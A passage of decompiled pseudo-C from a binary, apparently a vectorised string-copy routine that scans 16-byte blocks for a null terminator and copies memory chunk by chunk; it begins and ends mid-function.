  auVar42[4] = -(pcVar36[0x14] == '\0');
  auVar42[5] = -(pcVar36[0x15] == '\0');
  auVar42[6] = -(pcVar36[0x16] == '\0');
  auVar42[7] = -(pcVar36[0x17] == '\0');
  auVar42[8] = -(pcVar36[0x18] == '\0');
  auVar42[9] = -(pcVar36[0x19] == '\0');
  auVar42[10] = -(pcVar36[0x1a] == '\0');
  auVar42[0xb] = -(pcVar36[0x1b] == '\0');
  auVar42[0xc] = -(pcVar36[0x1c] == '\0');
  auVar42[0xd] = -(pcVar36[0x1d] == '\0');
  auVar42[0xe] = -(pcVar36[0x1e] == '\0');
  auVar42[0xf] = -(pcVar36[0x1f] == '\0');
  uVar3 = (ushort)(SUB161(auVar42 >> 7,0) & 1) | (ushort)(SUB161(auVar42 >> 0xf,0) & 1) << 1 |
          (ushort)(SUB161(auVar42 >> 0x17,0) & 1) << 2 |
          (ushort)(SUB161(auVar42 >> 0x1f,0) & 1) << 3 |
          (ushort)(SUB161(auVar42 >> 0x27,0) & 1) << 4 |
          (ushort)(SUB161(auVar42 >> 0x2f,0) & 1) << 5 |
          (ushort)(SUB161(auVar42 >> 0x37,0) & 1) << 6 |
          (ushort)(SUB161(auVar42 >> 0x3f,0) & 1) << 7 |
          (ushort)(SUB161(auVar42 >> 0x47,0) & 1) << 8 |
          (ushort)(SUB161(auVar42 >> 0x4f,0) & 1) << 9 |
          (ushort)(SUB161(auVar42 >> 0x57,0) & 1) << 10 |
          (ushort)(SUB161(auVar42 >> 0x5f,0) & 1) << 0xb |
          (ushort)(SUB161(auVar42 >> 0x67,0) & 1) << 0xc |
          (ushort)(SUB161(auVar42 >> 0x6f,0) & 1) << 0xd |
          (ushort)(SUB161(auVar42 >> 0x77,0) & 1) << 0xe | (ushort)(auVar42[0xf] >> 7) << 0xf;
  if (uVar3 != 0) {
    lVar34 = 0;
    if (uVar3 != 0) {
      for (; (uVar3 >> lVar34 & 1) == 0; lVar34 = lVar34 + 1) {
      }
    }
    lVar34 = (lVar34 + 0x10) - uVar33;
    (*(code *)(&DAT_00536fa4 + *(int *)(&DAT_00536fa4 + lVar34 * 4)))
              (param_1,pcVar36 + uVar33,lVar34,&DAT_00536fa4 + *(int *)(&DAT_00536fa4 + lVar34 * 4))
    ;
    return;
  }
  uVar32 = *(undefined8 *)(pcVar36 + uVar33 + 8);
  *(undefined8 *)*param_1 = *(undefined8 *)(pcVar36 + uVar33);
  *(undefined8 *)(*param_1 + 8) = uVar32;
LAB_004c2400:
  uVar33 = (ulong)param_2 & 0xf;
  uVar37 = (ulong)param_2 & 0xfffffffffffffff0;
  uVar32 = *(undefined8 *)(uVar37 + 0x18);
  cVar72 = *(char *)(uVar37 + 0x20);
  cVar74 = *(char *)(uVar37 + 0x21);
  cVar76 = *(char *)(uVar37 + 0x22);
  cVar78 = *(char *)(uVar37 + 0x23);
  cVar80 = *(char *)(uVar37 + 0x24);
  cVar82 = *(char *)(uVar37 + 0x25);
  cVar84 = *(char *)(uVar37 + 0x26);
  cVar86 = *(char *)(uVar37 + 0x27);
  cVar88 = *(char *)(uVar37 + 0x28);
  cVar90 = *(char *)(uVar37 + 0x29);
  cVar92 = *(char *)(uVar37 + 0x2a);
  cVar94 = *(char *)(uVar37 + 0x2b);
  cVar96 = *(char *)(uVar37 + 0x2c);
  cVar98 = *(char *)(uVar37 + 0x2d);
  cVar100 = *(char *)(uVar37 + 0x2e);
  cVar102 = *(char *)(uVar37 + 0x2f);
  *(undefined8 *)((long)param_1 + (0x10 - uVar33)) = *(undefined8 *)(uVar37 + 0x10);
  *(undefined8 *)((long)param_1 + (0x18 - uVar33)) = uVar32;
  auVar43[0] = -(auVar42[0] == cVar72);
  auVar43[1] = -(auVar42[1] == cVar74);
  auVar43[2] = -(auVar42[2] == cVar76);
  auVar43[3] = -(auVar42[3] == cVar78);
  auVar43[4] = -(auVar42[4] == cVar80);
  auVar43[5] = -(auVar42[5] == cVar82);
  auVar43[6] = -(auVar42[6] == cVar84);
  auVar43[7] = -(auVar42[7] == cVar86);
  auVar43[8] = -(auVar42[8] == cVar88);
  auVar43[9] = -(auVar42[9] == cVar90);
  auVar43[10] = -(auVar42[10] == cVar92);
  auVar43[0xb] = -(auVar42[0xb] == cVar94);
  auVar43[0xc] = -(auVar42[0xc] == cVar96);
  auVar43[0xd] = -(auVar42[0xd] == cVar98);
  auVar43[0xe] = -(auVar42[0xe] == cVar100);
  auVar43[0xf] = -(auVar42[0xf] == cVar102);
  uVar35 = (ulong)(ushort)((ushort)(SUB161(auVar43 >> 7,0) & 1) |
                           (ushort)(SUB161(auVar43 >> 0xf,0) & 1) << 1 |
                           (ushort)(SUB161(auVar43 >> 0x17,0) & 1) << 2 |
                           (ushort)(SUB161(auVar43 >> 0x1f,0) & 1) << 3 |
                           (ushort)(SUB161(auVar43 >> 0x27,0) & 1) << 4 |
                           (ushort)(SUB161(auVar43 >> 0x2f,0) & 1) << 5 |
                           (ushort)(SUB161(auVar43 >> 0x37,0) & 1) << 6 |
                           (ushort)(SUB161(auVar43 >> 0x3f,0) & 1) << 7 |
                           (ushort)(SUB161(auVar43 >> 0x47,0) & 1) << 8 |
                           (ushort)(SUB161(auVar43 >> 0x4f,0) & 1) << 9 |
                           (ushort)(SUB161(auVar43 >> 0x57,0) & 1) << 10 |
                           (ushort)(SUB161(auVar43 >> 0x5f,0) & 1) << 0xb |
                           (ushort)(SUB161(auVar43 >> 0x67,0) & 1) << 0xc |
                           (ushort)(SUB161(auVar43 >> 0x6f,0) & 1) << 0xd |
                           (ushort)(SUB161(auVar43 >> 0x77,0) & 1) << 0xe |
                          (ushort)(auVar43[0xf] >> 7) << 0xf);
  lVar34 = 0x20;
  if (uVar35 == 0) {
    cVar17 = *(char *)(uVar37 + 0x30);
    cVar18 = *(char *)(uVar37 + 0x31);
    cVar19 = *(char *)(uVar37 + 0x32);
    cVar20 = *(char *)(uVar37 + 0x33);
    cVar21 = *(char *)(uVar37 + 0x34);
    cVar22 = *(char *)(uVar37 + 0x35);
    cVar23 = *(char *)(uVar37 + 0x36);
    cVar24 = *(char *)(uVar37 + 0x37);
    cVar25 = *(char *)(uVar37 + 0x38);
    cVar26 = *(char *)(uVar37 + 0x39);
    cVar27 = *(char *)(uVar37 + 0x3a);
    cVar28 = *(char *)(uVar37 + 0x3b);
    cVar29 = *(char *)(uVar37 + 0x3c);
    cVar30 = *(char *)(uVar37 + 0x3d);
    cVar31 = *(char *)(uVar37 + 0x3e);
    bVar103 = *(byte *)(uVar37 + 0x3f);
    *(char *)((long)param_1 + (0x20 - uVar33)) = cVar72;
    *(char *)((long)param_1 + (0x21 - uVar33)) = cVar74;
    *(char *)((long)param_1 + (0x22 - uVar33)) = cVar76;
    *(char *)((long)param_1 + (0x23 - uVar33)) = cVar78;
    *(char *)((long)param_1 + (0x24 - uVar33)) = cVar80;
    *(char *)((long)param_1 + (0x25 - uVar33)) = cVar82;
    *(char *)((long)param_1 + (0x26 - uVar33)) = cVar84;
    *(char *)((long)param_1 + (0x27 - uVar33)) = cVar86;
    *(char *)((long)param_1 + (0x28 - uVar33)) = cVar88;
    *(char *)((long)param_1 + (0x29 - uVar33)) = cVar90;
    *(char *)((long)param_1 + (0x2a - uVar33)) = cVar92;
    *(char *)((long)param_1 + (0x2b - uVar33)) = cVar94;
    *(char *)((long)param_1 + (0x2c - uVar33)) = cVar96;
    *(char *)((long)param_1 + (0x2d - uVar33)) = cVar98;
    *(char *)((long)param_1 + (0x2e - uVar33)) = cVar100;
    *(char *)((long)param_1 + (0x2f - uVar33)) = cVar102;
    auVar44[0] = -(auVar43[0] == cVar17);
    auVar44[1] = -(auVar43[1] == cVar18);
    auVar44[2] = -(auVar43[2] == cVar19);
    auVar44[3] = -(auVar43[3] == cVar20);
    auVar44[4] = -(auVar43[4] == cVar21);
    auVar44[5] = -(auVar43[5] == cVar22);
    auVar44[6] = -(auVar43[6] == cVar23);
    auVar44[7] = -(auVar43[7] == cVar24);
    auVar44[8] = -(auVar43[8] == cVar25);
    auVar44[9] = -(auVar43[9] == cVar26);
    auVar44[10] = -(auVar43[10] == cVar27);
    auVar44[0xb] = -(auVar43[0xb] == cVar28);
    auVar44[0xc] = -(auVar43[0xc] == cVar29);
    auVar44[0xd] = -(auVar43[0xd] == cVar30);
    auVar44[0xe] = -(auVar43[0xe] == cVar31);
    auVar44[0xf] = -(auVar43[0xf] == bVar103);
    uVar35 = (ulong)(ushort)((ushort)(SUB161(auVar44 >> 7,0) & 1) |
                             (ushort)(SUB161(auVar44 >> 0xf,0) & 1) << 1 |
                             (ushort)(SUB161(auVar44 >> 0x17,0) & 1) << 2 |
                             (ushort)(SUB161(auVar44 >> 0x1f,0) & 1) << 3 |
                             (ushort)(SUB161(auVar44 >> 0x27,0) & 1) << 4 |
                             (ushort)(SUB161(auVar44 >> 0x2f,0) & 1) << 5 |
                             (ushort)(SUB161(auVar44 >> 0x37,0) & 1) << 6 |
                             (ushort)(SUB161(auVar44 >> 0x3f,0) & 1) << 7 |
                             (ushort)(SUB161(auVar44 >> 0x47,0) & 1) << 8 |
                             (ushort)(SUB161(auVar44 >> 0x4f,0) & 1) << 9 |
                             (ushort)(SUB161(auVar44 >> 0x57,0) & 1) << 10 |
                             (ushort)(SUB161(auVar44 >> 0x5f,0) & 1) << 0xb |
                             (ushort)(SUB161(auVar44 >> 0x67,0) & 1) << 0xc |
                             (ushort)(SUB161(auVar44 >> 0x6f,0) & 1) << 0xd |
                             (ushort)(SUB161(auVar44 >> 0x77,0) & 1) << 0xe |
                            (ushort)(auVar44[0xf] >> 7) << 0xf);
    lVar34 = 0x30;
    if (uVar35 == 0) {
      cVar72 = *(char *)(uVar37 + 0x40);
      cVar74 = *(char *)(uVar37 + 0x41);
      cVar76 = *(char *)(uVar37 + 0x42);
      cVar78 = *(char *)(uVar37 + 0x43);
      cVar80 = *(char *)(uVar37 + 0x44);
      cVar82 = *(char *)(uVar37 + 0x45);
      cVar84 = *(char *)(uVar37 + 0x46);
      cVar86 = *(char *)(uVar37 + 0x47);
      cVar88 = *(char *)(uVar37 + 0x48);
      cVar90 = *(char *)(uVar37 + 0x49);
      cVar92 = *(char *)(uVar37 + 0x4a);
      cVar94 = *(char *)(uVar37 + 0x4b);
      cVar96 = *(char *)(uVar37 + 0x4c);
      cVar98 = *(char *)(uVar37 + 0x4d);
      cVar100 = *(char *)(uVar37 + 0x4e);
      bVar104 = *(byte *)(uVar37 + 0x4f);
      *(char *)((long)param_1 + (0x30 - uVar33)) = cVar17;
      *(char *)((long)param_1 + (0x31 - uVar33)) = cVar18;
      *(char *)((long)param_1 + (0x32 - uVar33)) = cVar19;
      *(char *)((long)param_1 + (0x33 - uVar33)) = cVar20;
      *(char *)((long)param_1 + (0x34 - uVar33)) = cVar21;
      *(char *)((long)param_1 + (0x35 - uVar33)) = cVar22;
      *(char *)((long)param_1 + (0x36 - uVar33)) = cVar23;
      *(char *)((long)param_1 + (0x37 - uVar33)) = cVar24;
      *(char *)((long)param_1 + (0x38 - uVar33)) = cVar25;
      *(char *)((long)param_1 + (0x39 - uVar33)) = cVar26;
      *(char *)((long)param_1 + (0x3a - uVar33)) = cVar27;
      *(char *)((long)param_1 + (0x3b - uVar33)) = cVar28;
      *(char *)((long)param_1 + (0x3c - uVar33)) = cVar29;
      *(char *)((long)param_1 + (0x3d - uVar33)) = cVar30;
      *(char *)((long)param_1 + (0x3e - uVar33)) = cVar31;
      *(byte *)((long)param_1 + (0x3f - uVar33)) = bVar103;
      auVar45[0] = -(auVar44[0] == cVar72);
      auVar45[1] = -(auVar44[1] == cVar74);
      auVar45[2] = -(auVar44[2] == cVar76);
      auVar45[3] = -(auVar44[3] == cVar78);
      auVar45[4] = -(auVar44[4] == cVar80);
      auVar45[5] = -(auVar44[5] == cVar82);
      auVar45[6] = -(auVar44[6] == cVar84);
      auVar45[7] = -(auVar44[7] == cVar86);
      auVar45[8] = -(auVar44[8] == cVar88);
      auVar45[9] = -(auVar44[9] == cVar90);
      auVar45[10] = -(auVar44[10] == cVar92);
      auVar45[0xb] = -(auVar44[0xb] == cVar94);
      auVar45[0xc] = -(auVar44[0xc] == cVar96);
      auVar45[0xd] = -(auVar44[0xd] == cVar98);
      auVar45[0xe] = -(auVar44[0xe] == cVar100);
      auVar45[0xf] = -(auVar44[0xf] == bVar104);
      uVar35 = (ulong)(ushort)((ushort)(SUB161(auVar45 >> 7,0) & 1) |
                               (ushort)(SUB161(auVar45 >> 0xf,0) & 1) << 1 |
                               (ushort)(SUB161(auVar45 >> 0x17,0) & 1) << 2 |
                               (ushort)(SUB161(auVar45 >> 0x1f,0) & 1) << 3 |
                               (ushort)(SUB161(auVar45 >> 0x27,0) & 1) << 4 |
                               (ushort)(SUB161(auVar45 >> 0x2f,0) & 1) << 5 |
                               (ushort)(SUB161(auVar45 >> 0x37,0) & 1) << 6 |
                               (ushort)(SUB161(auVar45 >> 0x3f,0) & 1) << 7 |
                               (ushort)(SUB161(auVar45 >> 0x47,0) & 1) << 8 |
                               (ushort)(SUB161(auVar45 >> 0x4f,0) & 1) << 9 |
                               (ushort)(SUB161(auVar45 >> 0x57,0) & 1) << 10 |
                               (ushort)(SUB161(auVar45 >> 0x5f,0) & 1) << 0xb |
                               (ushort)(SUB161(auVar45 >> 0x67,0) & 1) << 0xc |
                               (ushort)(SUB161(auVar45 >> 0x6f,0) & 1) << 0xd |
                               (ushort)(SUB161(auVar45 >> 0x77,0) & 1) << 0xe |
                              (ushort)(auVar45[0xf] >> 7) << 0xf);
      lVar34 = 0x40;
      if (uVar35 == 0) {
        cVar102 = *(char *)(uVar37 + 0x50);
        cVar17 = *(char *)(uVar37 + 0x51);
        cVar18 = *(char *)(uVar37 + 0x52);
        cVar19 = *(char *)(uVar37 + 0x53);
        cVar20 = *(char *)(uVar37 + 0x54);
        cVar21 = *(char *)(uVar37 + 0x55);
        cVar22 = *(char *)(uVar37 + 0x56);
        cVar23 = *(char *)(uVar37 + 0x57);
        cVar24 = *(char *)(uVar37 + 0x58);
        cVar25 = *(char *)(uVar37 + 0x59);
        cVar26 = *(char *)(uVar37 + 0x5a);
        cVar27 = *(char *)(uVar37 + 0x5b);
        cVar28 = *(char *)(uVar37 + 0x5c);
        cVar29 = *(char *)(uVar37 + 0x5d);
        cVar30 = *(char *)(uVar37 + 0x5e);
        bVar103 = *(byte *)(uVar37 + 0x5f);
        *(char *)((long)param_1 + (0x40 - uVar33)) = cVar72;
        *(char *)((long)param_1 + (0x41 - uVar33)) = cVar74;
        *(char *)((long)param_1 + (0x42 - uVar33)) = cVar76;
        *(char *)((long)param_1 + (0x43 - uVar33)) = cVar78;
        *(char *)((long)param_1 + (0x44 - uVar33)) = cVar80;
        *(char *)((long)param_1 + (0x45 - uVar33)) = cVar82;
        *(char *)((long)param_1 + (0x46 - uVar33)) = cVar84;
        *(char *)((long)param_1 + (0x47 - uVar33)) = cVar86;
        *(char *)((long)param_1 + (0x48 - uVar33)) = cVar88;
        *(char *)((long)param_1 + (0x49 - uVar33)) = cVar90;
        *(char *)((long)param_1 + (0x4a - uVar33)) = cVar92;
        *(char *)((long)param_1 + (0x4b - uVar33)) = cVar94;
        *(char *)((long)param_1 + (0x4c - uVar33)) = cVar96;
        *(char *)((long)param_1 + (0x4d - uVar33)) = cVar98;
        *(char *)((long)param_1 + (0x4e - uVar33)) = cVar100;
        *(byte *)((long)param_1 + (0x4f - uVar33)) = bVar104;
        auVar46[0] = -(auVar45[0] == cVar102);
        auVar46[1] = -(auVar45[1] == cVar17);
        auVar46[2] = -(auVar45[2] == cVar18);
        auVar46[3] = -(auVar45[3] == cVar19);
        auVar46[4] = -(auVar45[4] == cVar20);
        auVar46[5] = -(auVar45[5] == cVar21);
        auVar46[6] = -(auVar45[6] == cVar22);
        auVar46[7] = -(auVar45[7] == cVar23);
        auVar46[8] = -(auVar45[8] == cVar24);
        auVar46[9] = -(auVar45[9] == cVar25);
        auVar46[10] = -(auVar45[10] == cVar26);
        auVar46[0xb] = -(auVar45[0xb] == cVar27);
        auVar46[0xc] = -(auVar45[0xc] == cVar28);
        auVar46[0xd] = -(auVar45[0xd] == cVar29);
        auVar46[0xe] = -(auVar45[0xe] == cVar30);
        auVar46[0xf] = -(auVar45[0xf] == bVar103);
        uVar35 = (ulong)(ushort)((ushort)(SUB161(auVar46 >> 7,0) & 1) |
                                 (ushort)(SUB161(auVar46 >> 0xf,0) & 1) << 1 |
                                 (ushort)(SUB161(auVar46 >> 0x17,0) & 1) << 2 |
                                 (ushort)(SUB161(auVar46 >> 0x1f,0) & 1) << 3 |
                                 (ushort)(SUB161(auVar46 >> 0x27,0) & 1) << 4 |
                                 (ushort)(SUB161(auVar46 >> 0x2f,0) & 1) << 5 |
                                 (ushort)(SUB161(auVar46 >> 0x37,0) & 1) << 6 |
                                 (ushort)(SUB161(auVar46 >> 0x3f,0) & 1) << 7 |
                                 (ushort)(SUB161(auVar46 >> 0x47,0) & 1) << 8 |
                                 (ushort)(SUB161(auVar46 >> 0x4f,0) & 1) << 9 |
                                 (ushort)(SUB161(auVar46 >> 0x57,0) & 1) << 10 |
                                 (ushort)(SUB161(auVar46 >> 0x5f,0) & 1) << 0xb |
                                 (ushort)(SUB161(auVar46 >> 0x67,0) & 1) << 0xc |
                                 (ushort)(SUB161(auVar46 >> 0x6f,0) & 1) << 0xd |
                                 (ushort)(SUB161(auVar46 >> 0x77,0) & 1) << 0xe |
                                (ushort)(auVar46[0xf] >> 7) << 0xf);
        lVar34 = 0x50;
        if (uVar35 == 0) {
          cVar72 = *(char *)(uVar37 + 0x60);
          cVar74 = *(char *)(uVar37 + 0x61);
          cVar76 = *(char *)(uVar37 + 0x62);
          cVar78 = *(char *)(uVar37 + 99);
          cVar80 = *(char *)(uVar37 + 100);
          cVar82 = *(char *)(uVar37 + 0x65);
          cVar84 = *(char *)(uVar37 + 0x66);
          cVar86 = *(char *)(uVar37 + 0x67);
          cVar88 = *(char *)(uVar37 + 0x68);
          cVar90 = *(char *)(uVar37 + 0x69);
          cVar92 = *(char *)(uVar37 + 0x6a);
          cVar94 = *(char *)(uVar37 + 0x6b);
          cVar96 = *(char *)(uVar37 + 0x6c);
          cVar98 = *(char *)(uVar37 + 0x6d);
          cVar100 = *(char *)(uVar37 + 0x6e);
          bVar104 = *(byte *)(uVar37 + 0x6f);
          *(char *)((long)param_1 + (0x50 - uVar33)) = cVar102;
          *(char *)((long)param_1 + (0x51 - uVar33)) = cVar17;
          *(char *)((long)param_1 + (0x52 - uVar33)) = cVar18;
          *(char *)((long)param_1 + (0x53 - uVar33)) = cVar19;
          *(char *)((long)param_1 + (0x54 - uVar33)) = cVar20;
          *(char *)((long)param_1 + (0x55 - uVar33)) = cVar21;
          *(char *)((long)param_1 + (0x56 - uVar33)) = cVar22;
          *(char *)((long)param_1 + (0x57 - uVar33)) = cVar23;
          *(char *)((long)param_1 + (0x58 - uVar33)) = cVar24;
          *(char *)((long)param_1 + (0x59 - uVar33)) = cVar25;
          *(char *)((long)param_1 + (0x5a - uVar33)) = cVar26;
          *(char *)((long)param_1 + (0x5b - uVar33)) = cVar27;
          *(char *)((long)param_1 + (0x5c - uVar33)) = cVar28;
          *(char *)((long)param_1 + (0x5d - uVar33)) = cVar29;
          *(char *)((long)param_1 + (0x5e - uVar33)) = cVar30;
          *(byte *)((long)param_1 + (0x5f - uVar33)) = bVar103;
          auVar47[0] = -(auVar46[0] == cVar72);
          auVar47[1] = -(auVar46[1] == cVar74);
          auVar47[2] = -(auVar46[2] == cVar76);
          auVar47[3] = -(auVar46[3] == cVar78);
          auVar47[4] = -(auVar46[4] == cVar80);
          auVar47[5] = -(auVar46[5] == cVar82);
          auVar47[6] = -(auVar46[6] == cVar84);
          auVar47[7] = -(auVar46[7] == cVar86);
          auVar47[8] = -(auVar46[8] == cVar88);
          auVar47[9] = -(auVar46[9] == cVar90);
          auVar47[10] = -(auVar46[10] == cVar92);
          auVar47[0xb] = -(auVar46[0xb] == cVar94);
          auVar47[0xc] = -(auVar46[0xc] == cVar96);
          auVar47[0xd] = -(auVar46[0xd] == cVar98);
          auVar47[0xe] = -(auVar46[0xe] == cVar100);
          auVar47[0xf] = -(auVar46[0xf] == bVar104);
          uVar35 = (ulong)(ushort)((ushort)(SUB161(auVar47 >> 7,0) & 1) |
                                   (ushort)(SUB161(auVar47 >> 0xf,0) & 1) << 1 |
                                   (ushort)(SUB161(auVar47 >> 0x17,0) & 1) << 2 |
                                   (ushort)(SUB161(auVar47 >> 0x1f,0) & 1) << 3 |
                                   (ushort)(SUB161(auVar47 >> 0x27,0) & 1) << 4 |
                                   (ushort)(SUB161(auVar47 >> 0x2f,0) & 1) << 5 |
                                   (ushort)(SUB161(auVar47 >> 0x37,0) & 1) << 6 |
                                   (ushort)(SUB161(auVar47 >> 0x3f,0) & 1) << 7 |
                                   (ushort)(SUB161(auVar47 >> 0x47,0) & 1) << 8 |
                                   (ushort)(SUB161(auVar47 >> 0x4f,0) & 1) << 9 |
                                   (ushort)(SUB161(auVar47 >> 0x57,0) & 1) << 10 |
                                   (ushort)(SUB161(auVar47 >> 0x5f,0) & 1) << 0xb |
                                   (ushort)(SUB161(auVar47 >> 0x67,0) & 1) << 0xc |
                                   (ushort)(SUB161(auVar47 >> 0x6f,0) & 1) << 0xd |
                                   (ushort)(SUB161(auVar47 >> 0x77,0) & 1) << 0xe |
                                  (ushort)(auVar47[0xf] >> 7) << 0xf);
          lVar34 = 0x60;
          if (uVar35 == 0) {
            cVar102 = *(char *)(uVar37 + 0x70);
            cVar17 = *(char *)(uVar37 + 0x71);
            cVar18 = *(char *)(uVar37 + 0x72);
            cVar19 = *(char *)(uVar37 + 0x73);
            cVar20 = *(char *)(uVar37 + 0x74);
            cVar21 = *(char *)(uVar37 + 0x75);
            cVar22 = *(char *)(uVar37 + 0x76);
            cVar23 = *(char *)(uVar37 + 0x77);
            cVar24 = *(char *)(uVar37 + 0x78);
            cVar25 = *(char *)(uVar37 + 0x79);
            cVar26 = *(char *)(uVar37 + 0x7a);
            cVar27 = *(char *)(uVar37 + 0x7b);
            cVar28 = *(char *)(uVar37 + 0x7c);
            cVar29 = *(char *)(uVar37 + 0x7d);
            cVar30 = *(char *)(uVar37 + 0x7e);
            bVar103 = *(byte *)(uVar37 + 0x7f);
            *(char *)((long)param_1 + (0x60 - uVar33)) = cVar72;
            *(char *)((long)param_1 + (0x61 - uVar33)) = cVar74;
            *(char *)((long)param_1 + (0x62 - uVar33)) = cVar76;
            *(char *)((long)param_1 + (99 - uVar33)) = cVar78;
            *(char *)((long)param_1 + (100 - uVar33)) = cVar80;
            *(char *)((long)param_1 + (0x65 - uVar33)) = cVar82;
            *(char *)((long)param_1 + (0x66 - uVar33)) = cVar84;
            *(char *)((long)param_1 + (0x67 - uVar33)) = cVar86;
            *(char *)((long)param_1 + (0x68 - uVar33)) = cVar88;
            *(char *)((long)param_1 + (0x69 - uVar33)) = cVar90;
            *(char *)((long)param_1 + (0x6a - uVar33)) = cVar92;
            *(char *)((long)param_1 + (0x6b - uVar33)) = cVar94;
            *(char *)((long)param_1 + (0x6c - uVar33)) = cVar96;
            *(char *)((long)param_1 + (0x6d - uVar33)) = cVar98;
            *(char *)((long)param_1 + (0x6e - uVar33)) = cVar100;
            *(byte *)((long)param_1 + (0x6f - uVar33)) = bVar104;
            auVar48[0] = -(auVar47[0] == cVar102);
            auVar48[1] = -(auVar47[1] == cVar17);
            auVar48[2] = -(auVar47[2] == cVar18);
            auVar48[3] = -(auVar47[3] == cVar19);
            auVar48[4] = -(auVar47[4] == cVar20);
            auVar48[5] = -(auVar47[5] == cVar21);
            auVar48[6] = -(auVar47[6] == cVar22);
            auVar48[7] = -(auVar47[7] == cVar23);
            auVar48[8] = -(auVar47[8] == cVar24);
            auVar48[9] = -(auVar47[9] == cVar25);
            auVar48[10] = -(auVar47[10] == cVar26);
            auVar48[0xb] = -(auVar47[0xb] == cVar27);
            auVar48[0xc] = -(auVar47[0xc] == cVar28);
            auVar48[0xd] = -(auVar47[0xd] == cVar29);
            auVar48[0xe] = -(auVar47[0xe] == cVar30);
            auVar48[0xf] = -(auVar47[0xf] == bVar103);
            uVar35 = (ulong)(ushort)((ushort)(SUB161(auVar48 >> 7,0) & 1) |
                                     (ushort)(SUB161(auVar48 >> 0xf,0) & 1) << 1 |
                                     (ushort)(SUB161(auVar48 >> 0x17,0) & 1) << 2 |
                                     (ushort)(SUB161(auVar48 >> 0x1f,0) & 1) << 3 |
                                     (ushort)(SUB161(auVar48 >> 0x27,0) & 1) << 4 |
                                     (ushort)(SUB161(auVar48 >> 0x2f,0) & 1) << 5 |
                                     (ushort)(SUB161(auVar48 >> 0x37,0) & 1) << 6 |
                                     (ushort)(SUB161(auVar48 >> 0x3f,0) & 1) << 7 |
                                     (ushort)(SUB161(auVar48 >> 0x47,0) & 1) << 8 |
                                     (ushort)(SUB161(auVar48 >> 0x4f,0) & 1) << 9 |
                                     (ushort)(SUB161(auVar48 >> 0x57,0) & 1) << 10 |
                                     (ushort)(SUB161(auVar48 >> 0x5f,0) & 1) << 0xb |
                                     (ushort)(SUB161(auVar48 >> 0x67,0) & 1) << 0xc |
                                     (ushort)(SUB161(auVar48 >> 0x6f,0) & 1) << 0xd |
                                     (ushort)(SUB161(auVar48 >> 0x77,0) & 1) << 0xe |
                                    (ushort)(auVar48[0xf] >> 7) << 0xf);
            lVar34 = 0x70;
            if (uVar35 == 0) {
              *(char *)((long)param_1 + (0x70 - uVar33)) = cVar102;
              *(char *)((long)param_1 + (0x71 - uVar33)) = cVar17;
              *(char *)((long)param_1 + (0x72 - uVar33)) = cVar18;
              *(char *)((long)param_1 + (0x73 - uVar33)) = cVar19;
              *(char *)((long)param_1 + (0x74 - uVar33)) = cVar20;
              *(char *)((long)param_1 + (0x75 - uVar33)) = cVar21;
              *(char *)((long)param_1 + (0x76 - uVar33)) = cVar22;
              *(char *)((long)param_1 + (0x77 - uVar33)) = cVar23;
              *(char *)((long)param_1 + (0x78 - uVar33)) = cVar24;
              *(char *)((long)param_1 + (0x79 - uVar33)) = cVar25;
              *(char *)((long)param_1 + (0x7a - uVar33)) = cVar26;
              *(char *)((long)param_1 + (0x7b - uVar33)) = cVar27;
              *(char *)((long)param_1 + (0x7c - uVar33)) = cVar28;
              *(char *)((long)param_1 + (0x7d - uVar33)) = cVar29;
              *(char *)((long)param_1 + (0x7e - uVar33)) = cVar30;
              *(byte *)((long)param_1 + (0x7f - uVar33)) = bVar103;
              pbVar38 = (byte *)(uVar37 + 0x80 & 0xffffffffffffffc0);
              pbVar40 = (byte *)((long)param_1 + (-(uVar37 - (long)pbVar38) - uVar33));
              bVar103 = *pbVar38;
              bVar104 = pbVar38[1];
              bVar105 = pbVar38[2];
              bVar106 = pbVar38[3];
              bVar107 = pbVar38[4];
              bVar108 = pbVar38[5];
              bVar109 = pbVar38[6];
              bVar110 = pbVar38[7];
              bVar111 = pbVar38[8];
              bVar112 = pbVar38[9];
              bVar113 = pbVar38[10];
              bVar114 = pbVar38[0xb];
              bVar115 = pbVar38[0xc];
              bVar116 = pbVar38[0xd];
              bVar117 = pbVar38[0xe];
              bVar118 = pbVar38[0xf];
              bVar119 = pbVar38[0x10];
              bVar120 = pbVar38[0x11];
              bVar121 = pbVar38[0x12];
              bVar122 = pbVar38[0x13];
              bVar123 = pbVar38[0x14];
              bVar124 = pbVar38[0x15];
              bVar125 = pbVar38[0x16];
              bVar126 = pbVar38[0x17];
              bVar127 = pbVar38[0x18];
              bVar128 = pbVar38[0x19];
              bVar129 = pbVar38[0x1a];
              bVar130 = pbVar38[0x1b];
              bVar131 = pbVar38[0x1c];
              bVar132 = pbVar38[0x1d];
              bVar133 = pbVar38[0x1e];
              bVar134 = pbVar38[0x1f];
              bVar135 = pbVar38[0x20];
              bVar136 = pbVar38[0x21];
              bVar137 = pbVar38[0x22];
              bVar138 = pbVar38[0x23];
              bVar139 = pbVar38[0x24];
              bVar140 = pbVar38[0x25];
              bVar141 = pbVar38[0x26];
              bVar142 = pbVar38[0x27];
              bVar143 = pbVar38[0x28];
              bVar144 = pbVar38[0x29];
              bVar145 = pbVar38[0x2a];
              bVar146 = pbVar38[0x2b];
              bVar147 = pbVar38[0x2c];
              bVar148 = pbVar38[0x2d];
              bVar149 = pbVar38[0x2e];
              bVar150 = pbVar38[0x2f];
              bVar151 = pbVar38[0x30];
              bVar152 = pbVar38[0x31];
              bVar153 = pbVar38[0x32];
              bVar154 = pbVar38[0x33];
              bVar155 = pbVar38[0x34];
              bVar156 = pbVar38[0x35];
              bVar157 = pbVar38[0x36];
              bVar158 = pbVar38[0x37];
              bVar159 = pbVar38[0x38];
              bVar160 = pbVar38[0x39];
              bVar161 = pbVar38[0x3a];
              bVar162 = pbVar38[0x3b];
              bVar163 = pbVar38[0x3c];
              bVar164 = pbVar38[0x3d];
              bVar165 = pbVar38[0x3e];
              bVar166 = pbVar38[0x3f];
              bVar55 = (bVar119 < bVar103) * bVar119 | (bVar119 >= bVar103) * bVar103;
              bVar56 = (bVar120 < bVar104) * bVar120 | (bVar120 >= bVar104) * bVar104;
              bVar57 = (bVar121 < bVar105) * bVar121 | (bVar121 >= bVar105) * bVar105;
              bVar58 = (bVar122 < bVar106) * bVar122 | (bVar122 >= bVar106) * bVar106;
              bVar59 = (bVar123 < bVar107) * bVar123 | (bVar123 >= bVar107) * bVar107;
              bVar60 = (bVar124 < bVar108) * bVar124 | (bVar124 >= bVar108) * bVar108;
              bVar61 = (bVar125 < bVar109) * bVar125 | (bVar125 >= bVar109) * bVar109;
              bVar62 = (bVar126 < bVar110) * bVar126 | (bVar126 >= bVar110) * bVar110;
